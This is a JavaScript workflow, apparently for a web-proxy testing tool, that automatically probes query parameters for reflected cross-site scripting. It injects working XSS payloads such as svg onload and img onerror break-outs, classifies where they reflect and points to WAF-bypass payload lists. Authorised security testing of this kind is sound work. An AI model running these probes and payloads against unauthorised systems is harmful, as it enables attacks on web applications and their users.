/**
 * ============================================================================
 *  ACTIVE WORKFLOW — XSS Prober (reflected, context-aware)
 * ============================================================================
 *  WHAT IT DOES
 *    For the selected request, injects a set of XSS canary payloads into each
 *    query parameter (one at a time), re-sends, and checks whether the payload
 *    is reflected UN-encoded in the response. It reports the reflection CONTEXT
 *    (HTML body / attribute / script / comment) so you know which break-out
 *    payload to use next.
 *
 *    It proves *reflection* automatically; you then confirm execution in a real
 *    browser (reflection + right context = XSS). This is the core of "prove it
 *    in every variant": run it, then escalate with payloads/xss/.
 *
 *  HOW TO RUN
 *    Right-click a request in HTTP History / Replay -> Run workflow -> XSS Prober.
 *    Build: Active Start -> Javascript(this) -> Active End.
 *
 *  ⚠ Only against authorised targets. Uses benign, non-persistent canaries.
 *
 *  @param {HttpInput} input   - { request, response }
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("XSS Prober: no request."); return; }

  // Unique canary so we can find our exact reflection and judge encoding.
  const rid = Math.random().toString(36).slice(2, 8);
  const marker = `cxss${rid}`;

  // Payloads carrying metacharacters that matter in different contexts.
  const payloads = [
    `${marker}<x>`,                              // raw < > survive? -> HTML injection
    `${marker}"'`,                               // quotes survive?  -> attribute break-out
    `"><svg onload=alert(${rid})>${marker}`,     // tag break-out
    `'><img src=x onerror=alert(${rid})>${marker}`,
    `javascript:alert(${rid})//${marker}`,       // href/src sinks
    `${marker}*/</script><script>alert(${rid})</script>`, // script-context break-out
  ];

  const bodyToString = (body) => {
    if (!body) return "";
    try { if (typeof body.toText === "function") return body.toText(); } catch (e) {}
    try { if (typeof body.toRaw === "function") return sdk.asString(body.toRaw()); } catch (e) {}
    try { return sdk.asString(body); } catch (e) {}
    return String(body);
  };

  // Inject `payload` into a single query parameter and send.
  const sendWithParam = async (paramName, payload) => {
    const spec = request.toSpec();
    const query = request.getQuery() || "";
    const parts = query.split("&").filter(Boolean);
    let replaced = false;
    const rebuilt = parts.map((p) => {
      const eq = p.indexOf("=");
      const name = eq === -1 ? p : p.slice(0, eq);
      if (name === paramName) { replaced = true; return name + "=" + encodeURIComponent(payload); }
      return p;
    });
    if (!replaced) rebuilt.push(paramName + "=" + encodeURIComponent(payload));
    const newQuery = rebuilt.join("&");
    try { spec.setQuery(newQuery); }
    catch (e) { try { spec.setPath(request.getPath() + "?" + newQuery); } catch (e2) {} }
    return sdk.requests.send(spec);
  };

  // Classify where the marker landed in the body.
  const classifyContext = (body) => {
    const i = body.indexOf(marker);
    if (i === -1) return null;
    const around = body.slice(Math.max(0, i - 80), i + 80);
    if (/<script[^>]*>[^<]*$/i.test(body.slice(0, i))) return "JavaScript / <script> context";
    if (/=["'][^"']*$/.test(body.slice(0, i))) return "HTML attribute value";
    if (/<!--[^>]*$/.test(body.slice(0, i))) return "HTML comment";
    return "HTML body / text";
  };

  const query = request.getQuery() || "";
  const paramNames = query.split("&").filter(Boolean).map((p) => (p.indexOf("=") === -1 ? p : p.slice(0, p.indexOf("="))));
  if (!paramNames.length) {
    sdk.console.log("XSS Prober: no query parameters to test. (Add params, or adapt for body/path.)");
    return;
  }

  let proven = false;
  for (const name of paramNames) {
    for (const payload of payloads) {
      let res;
      try { res = await sendWithParam(name, payload); } catch (e) { continue; }
      const body = bodyToString(res.response.getBody());
      if (!body) continue;

      // Did our RAW payload (with metacharacters) survive un-encoded?
      const rawReflected = body.indexOf(payload) !== -1;
      const markerReflected = body.indexOf(marker) !== -1;

      if (rawReflected) {
        proven = true;
        const ctx = classifyContext(body) || "unknown";
        sdk.console.log(`[XSS] param "${name}" reflects RAW payload (${ctx}): ${payload}`);
        await sdk.findings.create({
          title: `Reflected XSS likely — param "${name}"`,
          description:
            `Parameter "${name}" on ${request.getMethod()} ${request.getPath()} (${request.getHost()}) ` +
            `reflected the payload WITHOUT encoding:\n  ${payload}\nContext: ${ctx}\n\n` +
            `This is a strong reflected-XSS signal. Confirm execution in a browser and prove every ` +
            `context (payloads/xss/). Fix: context-aware output encoding + CSP.`,
          reporter: "Active: XSS Prober",
          request: res.request,
        });
        break; // next parameter
      } else if (markerReflected) {
        sdk.console.log(`[XSS] param "${name}" reflects marker but metacharacters appear encoded — try filter-bypass payloads/xss/waf-bypass.txt`);
      }
    }
  }

  if (!proven) sdk.console.log("XSS Prober: no un-encoded reflection found. Try stored/DOM sinks and payloads/xss/.");
}
